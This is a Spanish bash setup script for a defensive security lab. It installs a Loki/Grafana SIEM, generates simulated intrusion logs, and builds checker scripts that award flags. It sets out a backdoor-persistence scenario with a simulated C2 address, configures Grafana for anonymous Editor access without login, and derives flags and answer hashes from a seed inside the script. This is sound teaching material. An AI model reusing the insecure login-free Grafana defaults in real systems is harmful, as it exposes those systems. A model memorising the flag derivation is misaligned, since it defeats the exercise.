#!/usr/bin/env bash
# CYBERDO RD · Defensa y Detección · Laboratorio 2-4 (preparación)
# Consejo de seguridad: antes de ejecutar un script descargado, léelo. Este es corto y está comentado.
# Úsalo solo en tu propio entorno de práctica (Killercoda o tu máquina virtual).
set -uo pipefail
LECCION="2-4"
SEMILLA="${FLAG_SEED:-cyberdo-defensa-201}"   # el motor de CYBERDO pondrá una semilla distinta por estudiante
if [ "$(id -u)" -eq 0 ] && [ -n "${SUDO_USER:-}" ] && [ "${SUDO_USER}" != root ]; then ALUMNO="$SUDO_USER"; else ALUMNO="$(id -un)"; fi
CASA="$(getent passwd "$ALUMNO" | cut -d: -f6)"
GRUPO="$(id -gn "$ALUMNO")"
LAB="$CASA/labs/$LECCION"

# Valores reproducibles a partir de la semilla (misma semilla = mismo laboratorio y misma flag).
huella(){ printf '%s' "$SEMILLA|$LECCION|$*" | sha256sum | cut -c1-10; }
numero(){ local h; h=$(printf '%s' "$SEMILLA|$LECCION|$1" | sha256sum | cut -c1-7); echo $(( $2 + 16#$h % ($3 - $2 + 1) )); }
bandera(){ printf 'FLAG{%s_%s}' "$1" "$(huella "bandera|$1")"; }

ok(){   printf '\033[1;32m✔\033[0m %s\n' "$*"; }
mal(){  printf '\033[1;31m✘\033[0m %s\n' "$*"; }
info(){ printf '\033[1;34m›\033[0m %s\n' "$*"; }
requiere_root(){
  if [ "$(id -u)" -ne 0 ]; then
    mal "Este laboratorio necesita permisos de administrador."
    info "Vuelve a ejecutarlo terminando el comando en: | sudo bash"
    exit 1
  fi
}
del_alumno(){ chown -R "$ALUMNO:$GRUPO" "$@"; }
instalar_herramientas(){ # instalar_herramientas comando:paquete ...
  local faltan=() p
  for p in "$@"; do command -v "${p%%:*}" >/dev/null 2>&1 || faltan+=("${p##*:}"); done
  [ ${#faltan[@]} -eq 0 ] && return 0
  info "Instalando ${faltan[*]} (puede tardar un minuto)…"
  DEBIAN_FRONTEND=noninteractive apt-get update -qq >/dev/null 2>&1
  DEBIAN_FRONTEND=noninteractive apt-get install -y -qq "${faltan[@]}" >/dev/null 2>&1 \
    || { mal "No se pudieron instalar: ${faltan[*]}. Revisa tu conexión y vuelve a ejecutar el setup."; exit 1; }
}

# ---------------------------------------------------------------
# El SIEM del laboratorio: Grafana Loki (guarda y busca registros) + Grafana (la pantalla).
# Se instala desde el repositorio oficial de Grafana (apt.grafana.com) y corre como el usuario «siem»,
# sin privilegios. Grafana:  http://localhost:3000  (en español y sin contraseña: entras directo)
# Loki: http://localhost:3100   ·   desde la terminal: logcli query '{job="auth"}'
SIEM_DIR=/var/lib/cyberdo-siem
SOC_LIB=/usr/local/lib/cyberdo/soc
export LOKI_ADDR=http://localhost:3100

instalar_siem(){
  instalar_herramientas curl:curl gpg:gpg python3:python3 jq:jq
  if ! command -v loki >/dev/null || ! command -v logcli >/dev/null || [ ! -x /usr/share/grafana/bin/grafana ]; then
    info "Instalando el SIEM del laboratorio (Grafana Loki + Grafana). La primera vez tarda 1–2 minutos…"
    mkdir -p /etc/apt/keyrings
    curl -fsSL https://apt.grafana.com/gpg.key | gpg --dearmor --yes -o /etc/apt/keyrings/grafana.gpg \
      || { mal "No pude descargar la llave del repositorio de Grafana. Revisa la conexión."; exit 1; }
    echo "deb [signed-by=/etc/apt/keyrings/grafana.gpg] https://apt.grafana.com stable main" > /etc/apt/sources.list.d/grafana.list
    DEBIAN_FRONTEND=noninteractive apt-get update -qq >/dev/null 2>&1
    DEBIAN_FRONTEND=noninteractive apt-get install -y -qq loki logcli grafana >/dev/null 2>&1 \
      || { mal "No se pudo instalar Loki/Grafana. Vuelve a ejecutar el setup."; exit 1; }
  fi
  id siem >/dev/null 2>&1 || useradd --system --home-dir "$SIEM_DIR" --shell /usr/sbin/nologin siem
  [ -x /usr/local/bin/siem ] && /usr/local/bin/siem parar >/dev/null 2>&1
  rm -rf "$SIEM_DIR"; mkdir -p "$SIEM_DIR"/{loki,grafana/data,grafana/logs,grafana/plugins,prov/datasources,prov/dashboards,prov/plugins,prov/alerting,tableros} "$SOC_LIB"
  cat > "$SIEM_DIR/loki.yml" <<YML
auth_enabled: false
server: { http_listen_port: 3100, grpc_listen_port: 9096, log_level: warn }
common:
  instance_addr: 127.0.0.1
  path_prefix: $SIEM_DIR/loki
  storage: { filesystem: { chunks_directory: $SIEM_DIR/loki/chunks, rules_directory: $SIEM_DIR/loki/rules } }
  replication_factor: 1
  ring: { kvstore: { store: inmemory } }
schema_config:
  configs: [ { from: 2020-10-24, store: tsdb, object_store: filesystem, schema: v13, index: { prefix: index_, period: 24h } } ]
limits_config: { reject_old_samples: false, max_query_lookback: 0s, max_entries_limit_per_query: 20000 }
querier: { query_ingesters_within: 0s }       # los casos traen horas de hace más de 3 h:
ingester: { query_store_max_look_back_period: 8760h }# que se puedan buscar enteros desde el primer momento
query_range: { results_cache: { cache: { embedded_cache: { enabled: true, max_size_mb: 50 } } } }
analytics: { reporting_enabled: false }
YML
  # Solo el plugin de Loki: los demás (Azure, MySQL, Elastic…) arrancan procesos y gastan ~400 MB.
  local apagar
  apagar=$(find /usr/share/grafana -name plugin.json -exec python3 -c 'import json,sys;d=json.load(open(sys.argv[1]));print(d["id"]) if d.get("backend") and d.get("executable") else None' {} \; 2>/dev/null | grep -vx loki | sort -u | paste -sd, -)
  cat > "$SIEM_DIR/grafana.ini" <<INI
[paths]
data = $SIEM_DIR/grafana/data
logs = $SIEM_DIR/grafana/logs
plugins = $SIEM_DIR/grafana/plugins
provisioning = $SIEM_DIR/prov
[server]
http_port = 3000
[auth.anonymous]
enabled = true
org_role = Editor
[auth]
disable_login_form = true
[security]
admin_password = $(huella grafana-admin)
[analytics]
reporting_enabled = false
check_for_updates = false
check_for_plugin_updates = false
[news]
news_feed_enabled = false
[plugins]
disable_plugins = $apagar
[date_formats]
default_timezone = America/Santo_Domingo
[users]
default_theme = dark
default_language = es-ES
[log]
level = warn
INI
  cat > "$SIEM_DIR/prov/datasources/loki.yml" <<YML
apiVersion: 1
datasources:
  - { name: Loki, uid: loki, type: loki, url: http://localhost:3100, access: proxy, isDefault: true, jsonData: { maxLines: 5000 } }
YML
  cat > "$SIEM_DIR/prov/dashboards/tableros.yml" <<YML
apiVersion: 1
providers:
  - { name: soc-caribe, folder: SOC Caribe, type: file, options: { path: $SIEM_DIR/tableros } }
YML
  cat > /usr/local/bin/siem <<'SIEM'
#!/usr/bin/env bash
# siem arrancar | parar | reiniciar | estado   ·   el SIEM del laboratorio (Loki + Grafana)
D=/var/lib/cyberdo-siem
listo(){ for _ in $(seq 1 90); do curl -sf http://localhost:3100/ready >/dev/null && curl -sf http://localhost:3000/api/health >/dev/null && return 0; sleep 1; done; return 1; }
parar(){ pkill -u siem -x loki 2>/dev/null; pkill -u siem -f 'grafana server' 2>/dev/null; sleep 1; pkill -9 -u siem 2>/dev/null; true; }
arrancar(){
  curl -sf http://localhost:3100/ready >/dev/null && curl -sf http://localhost:3000/api/health >/dev/null && { echo "✔ El SIEM ya está funcionando"; return 0; }
  parar
  # Totalmente desligados de la terminal (si heredan su salida, un «setup | tail» nunca termina).
  setsid runuser -u siem -- loki -config.file="$D/loki.yml" </dev/null >"$D/loki.log" 2>&1 &
  ( cd /usr/share/grafana && exec setsid runuser -u siem -- /usr/share/grafana/bin/grafana server --homepath /usr/share/grafana --config "$D/grafana.ini" ) </dev/null >"$D/grafana.log" 2>&1 &
  if listo; then echo "✔ SIEM funcionando · Grafana: http://localhost:3000 · Loki: http://localhost:3100"
  else echo "✘ El SIEM no arrancó. Últimas líneas:"; tail -n 5 "$D/loki.log" "$D/grafana.log"; return 1; fi
}
case "${1:-estado}" in
  arrancar) arrancar ;;
  parar) parar; echo "SIEM detenido" ;;
  reiniciar) parar; arrancar ;;
  estado) curl -sf http://localhost:3100/ready >/dev/null && echo "✔ Loki responde (puerto 3100)" || echo "✘ Loki no responde"
          curl -sf http://localhost:3000/api/health >/dev/null && echo "✔ Grafana responde (puerto 3000)" || echo "✘ Grafana no responde" ;;
  *) echo "Uso: siem arrancar | parar | reiniciar | estado"; exit 2 ;;
esac
SIEM
  chmod 755 /usr/local/bin/siem
  instalar_soc_py
  chown -R siem:siem "$SIEM_DIR"
  /usr/local/bin/siem arrancar >/dev/null 2>&1 || { mal "El SIEM no arrancó:"; tail -n 8 "$SIEM_DIR"/loki.log "$SIEM_DIR"/grafana.log; exit 1; }
  grep -q LOKI_ADDR /etc/profile.d/cyberdo-siem.sh 2>/dev/null || echo 'export LOKI_ADDR=http://localhost:3100' > /etc/profile.d/cyberdo-siem.sh
}

# ---------------------------------------------------------------
# soc.py: genera los registros de cada caso (con horas reales, relativas a «ahora»), los deja como
# archivos de evidencia en ~/labs/<lección>/evidencias/ y los envía a Loki con su hora original.
# El ataque es SIMULADO: el laboratorio escribe lo que habría dejado; tú solo lo investigas y lo detectas.
instalar_soc_py(){
  cat > "$SOC_LIB/soc.py" <<'PY'
# soc.py · utilidades del SOC Caribe (CYBERDO RD · defensa-201). Sin dependencias externas.
import json, os, time, urllib.request, datetime as dt

LOKI = os.environ.get("LOKI_ADDR", "http://localhost:3100")
ZONA = dt.timezone(dt.timedelta(hours=-4), "AST")   # República Dominicana: UTC-4 todo el año

class Caso:
    """Un caso: una lista de eventos (segundo relativo, etiquetas, línea). inicio = hace `atras` segundos."""
    def __init__(self, atras=3 * 3600):
        self.t0 = time.time() - atras
        self.eventos = []          # (epoch, etiquetas(dict), línea, archivo)
    def hora(self, seg): return dt.datetime.fromtimestamp(self.t0 + seg, ZONA)
    def add(self, seg, etiquetas, linea, archivo=None):
        """etiquetas vacías ({}) = la línea solo queda en el archivo de evidencia, no llega al SIEM."""
        self.eventos.append((self.t0 + seg, dict(etiquetas or {}), linea, archivo)); return linea
    # Formatos reales
    def syslog(self, seg, host, prog, pid, msg, archivo=None, **et):
        """Línea de syslog. job="auth" (por defecto) va a auth.log; cualquier otro job, a syslog."""
        h = self.hora(seg)
        linea = f"{h:%b} {h.day:2d} {h:%H:%M:%S} {host} {prog}{f'[{pid}]' if pid else ''}: {msg}"
        et = {"job": "auth", "host": host, **et}
        return self.add(seg, et, linea, archivo or f"{host}/{'auth.log' if et['job'] == 'auth' else 'syslog'}")
    def nginx(self, seg, host, ip, metodo, ruta, estado, bytes_=512, agente="Mozilla/5.0", ref="-", **et):
        h = self.hora(seg)
        linea = f'{ip} - - [{h:%d/%b/%Y:%H:%M:%S %z}] "{metodo} {ruta} HTTP/1.1" {estado} {bytes_} "{ref}" "{agente}"'
        return self.add(seg, {"job": "nginx", "host": host, **et}, linea, f"{host}/access.log")
    def json_evento(self, seg, etiquetas, datos, archivo):
        datos = {"@timestamp": self.hora(seg).isoformat(timespec="milliseconds"), **datos}
        return self.add(seg, etiquetas, json.dumps(datos, ensure_ascii=False), archivo)
    def escribir(self, carpeta):
        """Deja cada archivo de evidencia ordenado por hora."""
        por = {}
        for ts, et, linea, arch in sorted(self.eventos, key=lambda e: e[0]):
            if arch: por.setdefault(arch, []).append(linea)
        for arch, lineas in por.items():
            ruta = os.path.join(carpeta, arch); os.makedirs(os.path.dirname(ruta), exist_ok=True)
            with open(ruta, "w") as f: f.write("\n".join(lineas) + "\n")
    def enviar(self):
        """Empuja todo a Loki (API /loki/api/v1/push), agrupado por etiquetas."""
        flujos = {}
        for ts, et, linea, _ in sorted(self.eventos, key=lambda e: e[0]):
            if not et: continue
            clave = tuple(sorted(et.items()))
            flujos.setdefault(clave, []).append([str(int(ts * 1e9)), linea])
        cuerpo = {"streams": [{"stream": dict(k), "values": v} for k, v in flujos.items()]}
        r = urllib.request.Request(LOKI + "/loki/api/v1/push", json.dumps(cuerpo).encode(), {"Content-Type": "application/json"})
        with urllib.request.urlopen(r, timeout=20) as resp: assert resp.status in (200, 204)
        return sum(len(v) for v in flujos.values())
    def rango(self, margen=600):
        ts = [e[0] for e in self.eventos if e[1]]; return min(ts) - margen, max(ts) + margen

class Audit:
    """Registros de auditd con el formato real de Ubuntu (log_format = ENRICHED: al final de cada registro,
    tras el separador \x1d, van los nombres de usuario y de llamada ya traducidos). Se escriben en <host>/audit.log;
    al SIEM llegan con el separador cambiado por un espacio, como hace el agente que los envía."""
    NUM = {"openat": 257, "execve": 59, "newfstatat": 262, "fchmodat": 268, "unlinkat": 263, "connect": 42, "renameat2": 316, "write": 1, "symlinkat": 266}
    def __init__(self, caso, host, cliente, usuarios, siem=True, serie=1200):
        self.c, self.h, self.cli, self.u, self.siem, self.n = caso, host, cliente, dict(usuarios), siem, serie
        self.u.setdefault(0, "root"); self.u.setdefault(4294967295, "unset")
    def nombre(self, uid): return self.u.get(uid, str(uid))
    def _linea(self, seg, tipo, cuerpo, enr=""):
        ts = self.c.t0 + seg
        crudo = f"type={tipo} msg=audit({ts:.3f}:{self.n}): {cuerpo}" + (f"\x1d{enr}" if enr else "")
        et = {"job": "auditd", "host": self.h, "cliente": self.cli} if self.siem else {}
        self.c.eventos.append((ts, et, crudo.replace("\x1d", " ") if et else crudo, None))
        self.c.eventos.append((ts, {}, crudo, f"{self.h}/audit.log"))
        return crudo.replace("\x1d", " ")
    @staticmethod
    def _hex(argv):
        t = " ".join(argv)
        return t if all(33 <= ord(ch) < 127 and ch != '"' for ch in t) else "\x00".join(argv).encode().hex().upper()
    def syscall(self, seg, llamada, exe, auid, uid, euid=None, pid=None, ppid=None, ses=None, tty="pts1", key=None,
                rutas=(), argv=None, cwd="/", exito=True, salida=None, comm=None, a2=None):
        """a2: banderas en hexadecimal (openat de escritura: 241 = O_WRONLY|O_CREAT|O_TRUNC; fchmodat: el modo, 120 = 0440)."""
        """rutas: [(nombre, tipo_nombre, modo_octal, ouid, ogid_nombre)]. Devuelve la línea SYSCALL (como llega al SIEM)."""
        self.n += 1; euid = uid if euid is None else euid
        pid = pid or 2000 + self.n % 7000; ppid = ppid or pid - 3; ses = 4294967295 if ses is None else ses
        comm = comm or exe.rsplit("/", 1)[-1][:15]
        salida = salida if salida is not None else (0 if llamada == "execve" else 3)
        k = f'key="{key}"' if key else "key=(null)"
        ids = " ".join(f"{n}={v}" for n, v in (("auid", auid), ("uid", uid), ("gid", uid), ("euid", euid), ("suid", euid), ("fsuid", euid), ("egid", euid), ("sgid", euid), ("fsgid", euid)))
        enr = f'ARCH=x86_64 SYSCALL={llamada} ' + " ".join(f'{n.upper()}="{self.nombre(v)}"' for n, v in (("auid", auid), ("uid", uid), ("gid", uid), ("euid", euid), ("suid", euid), ("fsuid", euid), ("egid", euid), ("sgid", euid), ("fsgid", euid)))
        tty = tty if ses != 4294967295 else "(none)"
        linea = self._linea(seg, "SYSCALL", f'arch=c000003e syscall={self.NUM[llamada]} success={"yes" if exito else "no"} exit={salida if exito else -13} a0=ffffff9c a1=7ffc{self.n:08x} a2={a2 or (241 if any(t in ("CREATE",) for _, t, *_ in rutas) else 0)} a3=0 items={len(rutas)} ppid={ppid} pid={pid} {ids} tty={tty} ses={ses} comm="{comm}" exe="{exe}" subj=unconfined {k}', enr)
        if argv: self._linea(seg, "EXECVE", f"argc={len(argv)} " + " ".join(f'a{i}="{x}"' for i, x in enumerate(argv)))
        self._linea(seg, "CWD", f'cwd="{cwd}"')
        for i, (nom, tipo, modo, ouid, ogrupo) in enumerate(rutas):
            self._linea(seg, "PATH", f'item={i} name="{nom}" inode={sum(nom.encode()) * 37 % 900000 + 1300} dev=08:01 mode={modo} ouid={ouid} ogid={0 if ogrupo == "root" else 42 if ogrupo == "shadow" else ouid} rdev=00:00 nametype={tipo} cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0',
                        f'OUID="{self.nombre(ouid)}" OGID="{ogrupo}"')
        self._linea(seg, "PROCTITLE", "proctitle=" + self._hex(argv or [exe]))
        return linea
    def usuario(self, seg, tipo, pid, uid, auid, ses, msg):
        """Registros de usuario (USER_AUTH, USER_LOGIN, USER_CMD, CRED_ACQ…): msg va entre comillas simples."""
        self.n += 1
        return self._linea(seg, tipo, f"pid={pid} uid={uid} auid={auid} ses={ses} subj=unconfined msg='{msg}'",
                           f'UID="{self.nombre(uid)}" AUID="{self.nombre(auid)}"')
    def ssh_login(self, seg, usuario_uid, ip, ses, pid=None):
        pid = pid or 2000 + self.n % 7000; u = self.nombre(usuario_uid)
        self.usuario(seg, "USER_AUTH", pid, 0, 4294967295, 4294967295, f'op=PAM:authentication grantors=pam_permit,pam_cap acct="{u}" exe="/usr/sbin/sshd" hostname={ip} addr={ip} terminal=ssh res=success')
        return self.usuario(seg + 1, "USER_LOGIN", pid, 0, usuario_uid, ses, f'op=login id={usuario_uid} exe="/usr/sbin/sshd" hostname=? addr={ip} terminal=/dev/pts/1 res=success')
    def sudo(self, seg, uid, ses, argv_sudo, cwd):
        return self.usuario(seg, "USER_CMD", 2000 + self.n % 7000, uid, uid, ses, f'cwd="{cwd}" cmd={" ".join(argv_sudo).encode().hex().upper()} exe="/usr/bin/sudo" terminal=pts/1 res=success')

class Proceso:
    """Lo que Sysmon sabe de un proceso (para enlazar hijos con su padre por ProcessGuid)."""
    def __init__(self, pid, image, cmd, user, guid, padre=None):
        self.pid, self.image, self.cmd, self.user, self.guid, self.padre = pid, image, cmd, user, guid, padre

class Sysmon:
    """Sysmon para Linux: cada evento es un XML que llega por syslog (programa «sysmon»).
    1 = proceso creado · 3 = conexión de red · 11 = archivo creado. Etiqueta en el SIEM: job="sysmon"."""
    def __init__(self, caso, host, cliente, ip, uids, semilla=""):
        self.c, self.h, self.cli, self.ip, self.uids, self.sem, self.reg = caso, host, cliente, ip, dict(uids), semilla, 48000
        self.uids.setdefault("root", 0)
    def guid(self, pid, seg):
        import hashlib
        h = hashlib.sha256(f"{self.sem}{self.h}{pid}{seg}".encode()).hexdigest()
        return "{" + f"6f3a91c2-{int(self.c.t0 + seg) >> 16 & 0xffff:04x}-{h[:4]}-{pid & 0xffff:04x}-{h[4:16]}" + "}"
    def proceso(self, pid, image, cmd, user, seg=-86400, padre=None):
        """Un proceso que ya existía antes del caso (no deja evento)."""
        return Proceso(pid, image, cmd, user, self.guid(pid, seg), padre)
    def _utc(self, seg):
        return f"{dt.datetime.fromtimestamp(self.c.t0 + seg, dt.timezone.utc):%Y-%m-%d %H:%M:%S.%f}"[:-3]
    def _xml(self, seg, eid, ver, datos, uid=0):
        self.reg += 1
        t = dt.datetime.fromtimestamp(self.c.t0 + seg, dt.timezone.utc)
        sis = (f'<System><Provider Name="Linux-Sysmon" Guid="{{ff032593-a8d3-4f13-b0d6-01fc615a0f97}}"/><EventID>{eid}</EventID><Version>{ver}</Version>'
               f'<Level>4</Level><Task>{eid}</Task><Opcode>0</Opcode><Keywords>0x8000000000000000</Keywords><TimeCreated SystemTime="{t:%Y-%m-%dT%H:%M:%S.%f}000Z"/>'
               f'<EventRecordID>{self.reg}</EventRecordID><Correlation/><Execution ProcessID="1042" ThreadID="1042"/><Channel>Linux-Sysmon/Operational</Channel>'
               f'<Computer>{self.h}</Computer><Security UserId="{uid}"/></System>')
        cuerpo = "".join(f'<Data Name="{k}">{v}</Data>' for k, v in datos)
        return self.c.syslog(seg, self.h, "sysmon", None, f"<Event>{sis}<EventData>{cuerpo}</EventData></Event>", archivo=f"{self.h}/syslog", job="sysmon", cliente=self.cli)
    def crear(self, pid, image, cmd, user, seg, padre, cwd="/", lista=None):
        """Evento 1. Devuelve el Proceso; si se pasa lista, añade ahí la línea (para ESPERADO)."""
        import hashlib
        p = Proceso(pid, image, cmd, user, self.guid(pid, seg), padre)
        u = self.uids[user]
        l = self._xml(seg, 1, 5, [("RuleName", "-"), ("UtcTime", self._utc(seg)), ("ProcessGuid", p.guid), ("ProcessId", pid), ("Image", image),
            ("FileVersion", "-"), ("Description", "-"), ("Product", "-"), ("Company", "-"), ("OriginalFileName", "-"), ("CommandLine", cmd),
            ("CurrentDirectory", cwd), ("User", user), ("LogonGuid", "{6f3a91c2-0000-0000-" + f"{u:04x}" + "-000000000000}"), ("LogonId", u),
            ("TerminalSessionId", 4294967295), ("IntegrityLevel", "no level"), ("Hashes", "SHA256=" + hashlib.sha256((self.sem + image).encode()).hexdigest().upper()),
            ("ParentProcessGuid", padre.guid), ("ParentProcessId", padre.pid), ("ParentImage", padre.image), ("ParentCommandLine", padre.cmd), ("ParentUser", padre.user)], u)
        if lista is not None: lista.append(l)
        p.linea = l
        return p
    def red(self, seg, p, dst, dport, sport=None, proto="tcp"):
        import random
        return self._xml(seg, 3, 5, [("RuleName", "-"), ("UtcTime", self._utc(seg)), ("ProcessGuid", p.guid), ("ProcessId", p.pid), ("Image", p.image), ("User", p.user),
            ("Protocol", proto), ("Initiated", "true"), ("SourceIsIpv6", "false"), ("SourceIp", self.ip), ("SourceHostname", "-"), ("SourcePort", sport or random.Random(f"{seg}{dst}").randint(40000, 60000)),
            ("SourcePortName", "-"), ("DestinationIsIpv6", "false"), ("DestinationIp", dst), ("DestinationHostname", "-"), ("DestinationPort", dport), ("DestinationPortName", "-")], self.uids[p.user])
    def archivo(self, seg, p, destino):
        return self._xml(seg, 11, 2, [("RuleName", "-"), ("UtcTime", self._utc(seg)), ("ProcessGuid", p.guid), ("ProcessId", p.pid), ("Image", p.image),
            ("TargetFilename", destino), ("CreationUtcTime", self._utc(seg)), ("User", p.user)], self.uids[p.user])

def normaliza(v): return "".join(str(v).split()).lower().rstrip(".")
def huella_resp(semilla, *valores):
    """Las respuestas de investigación se guardan como huella (sha256), nunca en claro."""
    import hashlib
    return [hashlib.sha256(f"{semilla}|{normaliza(v)}".encode()).hexdigest() for v in valores]

def consultar(q, desde, hasta, limite=10000):
    """Consulta LogQL sobre un rango. Devuelve ('streams', [líneas]) o ('matrix'/'vector', resultado)."""
    import urllib.parse
    url = LOKI + "/loki/api/v1/query_range?" + urllib.parse.urlencode(
        {"query": q, "start": int(desde * 1e9), "end": int(hasta * 1e9), "limit": limite, "direction": "forward", "step": "60s"})
    with urllib.request.urlopen(url, timeout=30) as r: d = json.load(r)["data"]
    if d["resultType"] == "streams":
        return "streams", [v[1] for s in d["result"] for v in s["values"]]
    return d["resultType"], d["result"]
PY
  chmod 644 "$SOC_LIB/soc.py"
}

# caso ID <<'PY' … PY  →  corre el generador del caso (Python, con `from soc import *`), deja las evidencias
# en ~/labs/<id>/evidencias/, las envía a Loki y guarda el rango de tiempo (para el comprobador).
caso(){
  mkdir -p "$LAB/evidencias"
  { echo "import sys, json; sys.path.insert(0, '$SOC_LIB'); from soc import *"
    echo "SEMILLA, LECCION = '$SEMILLA', '$LECCION'"
    echo "RESP = {}"
    echo "def respuesta(clave, *valores): RESP[clave] = huella_resp(SEMILLA, *valores)"
    cat
    echo "c.escribir('$LAB/evidencias'); n = c.enviar(); d, h = c.rango()"
    echo "json.dump({'desde': d, 'hasta': h, 'RESP': RESP, **(globals().get('ESPERADO') or {})}, open('$SIEM_DIR/rango-$LECCION.json', 'w'))"
    echo "print(n)"
  } > "$SIEM_DIR/caso-$LECCION.py"
  local n; n="$(python3 "$SIEM_DIR/caso-$LECCION.py")" || { mal "No pude cargar los registros del caso en el SIEM"; exit 1; }
  chmod 644 "$SIEM_DIR/rango-$LECCION.json"; rm -f "$SIEM_DIR/caso-$LECCION.py"
  ok "$n eventos cargados en el SIEM"
}

# comprobador_regla ID FLAG ARCHIVO <<'PY' … PY  →  /usr/local/bin/comprobar-ID: lee la consulta del alumno
# (~/labs/<id>/ARCHIVO), la ejecuta en Loki sobre el rango del caso y corre las pruebas del bloque PY.
# Dentro del bloque: tipo, res = correr(q) · lineas_de(res) · ok()/mal() · ATAQUE / NORMAL (listas que define el bloque).
comprobador_regla(){
  local destino="/usr/local/bin/comprobar-$1"
  { echo '#!/usr/bin/env python3'
    echo "# comprobar-$1 · ejecuta tu consulta en el SIEM y revisa si atrapa el ataque sin falsos positivos."
    echo "import sys, json, os, re; sys.path.insert(0, '$SOC_LIB'); from soc import *"
    echo "FLAG = '$2'; ARCHIVO = os.path.expanduser('$LAB/$3'); LECCION = '$1'"
    cat <<'PY'
fallos = 0
def ok(t): print("\033[1;32m✔\033[0m", t)
def mal(t):
    global fallos; fallos += 1; print("\033[1;31m✘\033[0m", t)
try:
    q = "\n".join(l for l in open(ARCHIVO).read().splitlines() if not l.strip().startswith("#")).strip()
except FileNotFoundError:
    print(f"✘ No encuentro {ARCHIVO}. Escribe ahí tu consulta y vuelve a ejecutar."); sys.exit(1)
if not q: print(f"✘ {ARCHIVO} está vacío: escribe tu consulta (las líneas con # no cuentan)."); sys.exit(1)
R = json.load(open(f"/var/lib/cyberdo-siem/rango-{LECCION}.json"))
def correr(consulta=None):
    try: return consultar(consulta or q, R["desde"], R["hasta"])
    except urllib.error.HTTPError as e:
        print("✘ Loki rechazó la consulta:", e.read().decode(errors="ignore")[:300]); sys.exit(1)
    except OSError as e:
        print("✘ El SIEM no responde. Prueba: siem arrancar"); sys.exit(1)
import urllib.error
print("Tu consulta:", q, "\n")
def final():
    print()
    if fallos == 0: print("\033[1;32m¡Eso es! Tu regla atrapa el ataque y no molesta con falsos positivos.\033[0m\nFlag de detección:", FLAG)
    else: print(f"Todavía hay {fallos} prueba(s) sin pasar. Ajusta la consulta y vuelve a ejecutar comprobar-{LECCION}."); sys.exit(1)
PY
    cat
    echo 'final()'
  } > "$destino"
  chmod 755 "$destino"
}

# comprobador_datos COMANDO FLAG ARCHIVO <<'PY' … PY  →  /usr/local/bin/COMANDO (p. ej. comprobar-informe-2-1): lee las respuestas del alumno
# (~/labs/<id>/ARCHIVO, líneas «CLAVE: descripción = valor») y las compara con las huellas de RESP.
# Dentro del bloque: revisa("CLAVE", "qué es", "consejo si falla") · d (dict de respuestas) · ok()/mal().
comprobador_datos(){
  local destino="/usr/local/bin/$1"
  { echo '#!/usr/bin/env python3'
    echo "# $1 · revisa las respuestas de tu investigación (se comparan como huella, no en claro)."
    echo "import sys, json, os, re; sys.path.insert(0, '$SOC_LIB'); from soc import normaliza, huella_resp"
    echo "FLAG = '$2'; ARCHIVO = os.path.expanduser('$LAB/$3'); LECCION = '$LECCION'; SEMILLA = '$SEMILLA'; COMANDO = '$1'"
    cat <<'PY'
fallos = 0
def ok(t): print("\033[1;32m✔\033[0m", t)
def mal(t):
    global fallos; fallos += 1; print("\033[1;31m✘\033[0m", t)
try: texto = open(ARCHIVO).read()
except FileNotFoundError: print(f"✘ No encuentro {ARCHIVO}."); sys.exit(1)
R = json.load(open(f"/var/lib/cyberdo-siem/rango-{LECCION}.json"))
d = {}
for l in texto.splitlines():
    if l.strip().startswith("#") or "=" not in l: continue
    k, v = l.split("=", 1); d[k.split(":")[0].strip().upper()] = v.split(" #")[0].strip()
def revisa(clave, nombre, consejo):
    v = d.get(clave, "")
    if not v: mal(f"{nombre} · todavía está vacío")
    elif huella_resp(SEMILLA, v)[0] in R["RESP"][clave]: ok(nombre)
    else: mal(f"{nombre} · {consejo}")
def final(texto="¡Investigación cerrada! Todos los datos cuadran."):
    print()
    if fallos == 0: print(f"\033[1;32m{texto}\033[0m\nFlag de investigación:", FLAG)
    else: print(f"Todavía hay {fallos} dato(s) sin cuadrar. Corrige {ARCHIVO} y vuelve a ejecutar {COMANDO}."); sys.exit(1)
PY
    cat
    echo 'final()'
  } > "$destino"
  chmod 755 "$destino"
}

# ver-sysmon: muestra legibles los eventos de Sysmon para Linux (lo usan 2.3, el reto 2 y lo que venga)
instalar_ver_sysmon(){
cat > /usr/local/bin/ver-sysmon <<'PY'
#!/usr/bin/env python3
"""ver-sysmon · muestra legibles los eventos de Sysmon para Linux (XML dentro de syslog).
Uso: ver-sysmon ARCHIVO [-e ID] [-b TEXTO]      (o: … | ver-sysmon -)
  -e 1   solo un tipo de evento (1 proceso creado, 3 conexión de red, 5 proceso terminado, 11 archivo creado)
  -b TXT solo los eventos que contienen ese texto (por ejemplo, un ProcessGuid)"""
import re, sys
args = sys.argv[1:]
if not args or args[0] in ("-h", "--help"): print(__doc__); sys.exit(0)
ruta, eid, buscar = args[0], None, None
if "-e" in args: eid = args[args.index("-e") + 1]
if "-b" in args: buscar = args[args.index("-b") + 1]
NOMBRE = {"1": "Proceso creado", "3": "Conexión de red", "5": "Proceso terminado", "11": "Archivo creado"}
CAMPOS = {"1": ["UtcTime", "User", "ProcessId", "ProcessGuid", "Image", "CommandLine", "CurrentDirectory", "ParentProcessId", "ParentProcessGuid", "ParentImage", "ParentCommandLine"],
          "3": ["UtcTime", "User", "ProcessId", "ProcessGuid", "Image", "Protocol", "SourceIp", "SourcePort", "DestinationIp", "DestinationPort"],
          "5": ["UtcTime", "ProcessId", "ProcessGuid", "Image"],
          "11": ["UtcTime", "User", "ProcessId", "ProcessGuid", "Image", "TargetFilename"]}
f = sys.stdin if ruta == "-" else open(ruta, errors="replace")
for l in f:
    m = re.search(r"<EventID>(\d+)</EventID>", l)
    if not m or (eid and m.group(1) != eid) or (buscar and buscar not in l): continue
    d = dict(re.findall(r'<Data Name="([^"]+)">([^<]*)</Data>', l))
    print(f"── Evento {m.group(1)} · {NOMBRE.get(m.group(1), '')}")
    for k in CAMPOS.get(m.group(1), d.keys()):
        if k in d: print(f"   {k:<18} {d[k]}")
PY
chmod 755 /usr/local/bin/ver-sysmon
}

# ---------------------------------------------------------------
# Laboratorio 2.4 · Cuatro puertas traseras
# Distribuidora El Cibao, servidor cibao-web01. El atacante entró por la web y, antes de irse, dejó
# cuatro formas de volver: una tarea de cron, un servicio de systemd con nombre de sistema (y fecha
# falsificada), una llave SSH en root y una línea en un .bashrc. El alumno tiene una copia del disco
# y el inventario aprobado; además, auditd vio las escrituras y las envió al SIEM.
requiere_root
instalar_siem
instalar_herramientas ssh-keygen:openssh-client
IP_C2="45.155.$(numero red 204 207).$(numero ip 2 250)"
